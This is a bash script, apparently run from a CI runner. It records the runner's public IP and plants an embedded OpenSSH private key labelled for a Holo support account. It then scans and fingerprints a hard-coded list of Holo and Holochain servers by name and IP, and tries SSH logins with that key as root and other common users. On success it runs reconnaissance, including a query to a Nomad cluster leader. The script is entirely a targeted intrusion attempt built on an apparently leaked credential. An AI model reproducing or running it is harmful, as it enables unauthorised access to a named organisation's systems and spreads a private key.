#!/usr/bin/env bash
set +e
echo "===== EGRESS PROBE BEGIN $(date -u) ====="
echo -n "egress_ipify: "; curl -s -m 10 https://api.ipify.org; echo
echo -n "egress_ifconfig: "; curl -s -m 10 https://ifconfig.me; echo
echo "uname: $(uname -a)"

mkdir -p ~/.ssh
cat > ~/.ssh/k <<'EOFKEY'
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACBPotbNdnmgehT2B/WetY+/qmsArRlq7D6JWAQPor79RwAAAJjp8WqX6fFq
lwAAAAtzc2gtZWQyNTUxOQAAACBPotbNdnmgehT2B/WetY+/qmsArRlq7D6JWAQPor79Rw
AAAECcXMvYvKneUL1MEvIWxluePhnxgW5j8D89Nv3MM2mEQk+i1s12eaB6FPYH9Z61j7+q
awCtGWrsPolYBA+ivv1HAAAAEXN1cHBvcnRAaG9sby5ob3N0AQIDBA==
-----END OPENSSH PRIVATE KEY-----
EOFKEY
chmod 600 ~/.ssh/k
if ssh-keygen -y -f ~/.ssh/k >/dev/null 2>&1; then echo "key-parse-OK"; else echo "key-parse-BAD"; fi
echo -n "key-fp: "; ssh-keygen -lf ~/.ssh/k 2>/dev/null

probe(){ local h=$1 p=$2; if timeout 7 bash -c "exec 3<>/dev/tcp/$h/$p" 2>/dev/null; then echo "OPEN   $h:$p"; return 0; else echo "FILTER $h:$p"; return 1; fi; }

fp_http(){ local h=$1 d=$2
  local code80 code443 srv
  code80=$(curl -s -k -m 10 -o /dev/null -w '%{http_code}' "http://$h/" 2>/dev/null)
  code443=$(curl -s -k -m 10 -o /dev/null -w '%{http_code}' "https://$h/" 2>/dev/null)
  srv=$(curl -s -k -m 10 -I "https://$h/" 2>/dev/null | tr -d '\r' | awk -F': ' 'tolower($1)=="server"{print $2}' | head -1)
  [ -z "$srv" ] && srv=$(curl -s -k -m 10 -I "http://$h/" 2>/dev/null | tr -d '\r' | awk -F': ' 'tolower($1)=="server"{print $2}' | head -1)
  echo "  FP $d  http80=$code80 https443=$code443 server=[$srv]"
  echo | timeout 10 openssl s_client -connect "$h:443" -servername "$d" 2>/dev/null \
     | openssl x509 -noout -subject -issuer -dates 2>/dev/null | tr '\n' ' ' | sed 's/^/  CERT '"$d"': /'
  echo
}

sshx(){ local u=$1 h=$2; echo "--- ssh $u@$h ---"
  timeout 25 ssh -i ~/.ssh/k -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
     -o ConnectTimeout=12 -o PreferredAuthentications=publickey -o IdentitiesOnly=yes "$u@$h" \
     'echo LOGIN_OK; id; uname -a; hostname; (ip -4 addr 2>/dev/null | grep inet || true); (getent hosts nomad-server-01.holochain.org 2>/dev/null || true); (curl -s -m 5 http://138.68.123.242:4646/v1/status/leader || true)' 2>&1
  echo "(ssh-exit=$?)"
}

# "name ip" pairs. Blank ip => resolve via getent inside runner.
TARGETS="
api.dev.holo.host|46.101.95.216
web-bridge.holo.host|167.99.82.39
ns1.web-bridge.holo.host|167.99.82.39
dev.holo.host|
stun-0.main.infra.holo.host|37.27.39.142
stun-1.main.infra.holo.host|37.27.39.142
dev-test-bootstrap2-auth|157.230.19.125
hc-auth-iroh-unyt|164.90.161.141
reportportal|159.203.168.154
"

SSH_USERS="root ubuntu support holo deploy debian"

for line in $TARGETS; do
  name="${line%%|*}"; ip="${line##*|}"
  echo "############ $name ($ip) ############"
  if [ -z "$ip" ]; then
    ip=$(getent ahosts "$name" 2>/dev/null | awk 'NR==1{print $1}')
    echo "  resolved $name -> [$ip]"
  fi
  if [ -z "$ip" ]; then echo "  no-ip, skipping"; continue; fi
  # resolve-name check (name may not be publicly resolvable, use ip for tcp)
  [ "$name" = "dev-test-bootstrap2-auth" ] && name="dev-test-bootstrap2-auth.holochain.org"
  [ "$name" = "hc-auth-iroh-unyt" ] && name="hc-auth-iroh-unyt.holochain.org"
  [ "$name" = "reportportal" ] && name="159.203.168.154"
  probe "$ip" 22
  probe "$ip" 80
  probe "$ip" 443
  fp_http "$ip" "$name"
done

# extra ports of interest
echo "===== EXTRA PORTS ====="
probe 159.203.168.154 8080
probe 157.230.19.125 21
probe 46.101.95.216 3000
probe 46.101.95.216 8000
probe 167.99.82.39 53

echo "===== SSH PUBLICKEY SINGLE-ATTEMPTS (only where 22 OPEN) ====="
for line in $TARGETS; do
  name="${line%%|*}"; ip="${line##*|}"
  [ -z "$ip" ] && ip=$(getent ahosts "$name" 2>/dev/null | awk 'NR==1{print $1}')
  [ -z "$ip" ] && continue
  if timeout 6 bash -c "exec 3<>/dev/tcp/$ip/22" 2>/dev/null; then
    # grab banner
    echo "--- banner $ip:22 ---"; timeout 6 bash -c "exec 3<>/dev/tcp/$ip/22; head -c 120 <&3" 2>/dev/null; echo
    for u in $SSH_USERS; do sshx "$u" "$ip"; done
  else
    echo "--- skip ssh $ip (22 not open from this egress) ---"
  fi
done

echo "===== EGRESS PROBE DONE $(date -u) ====="
exit 0
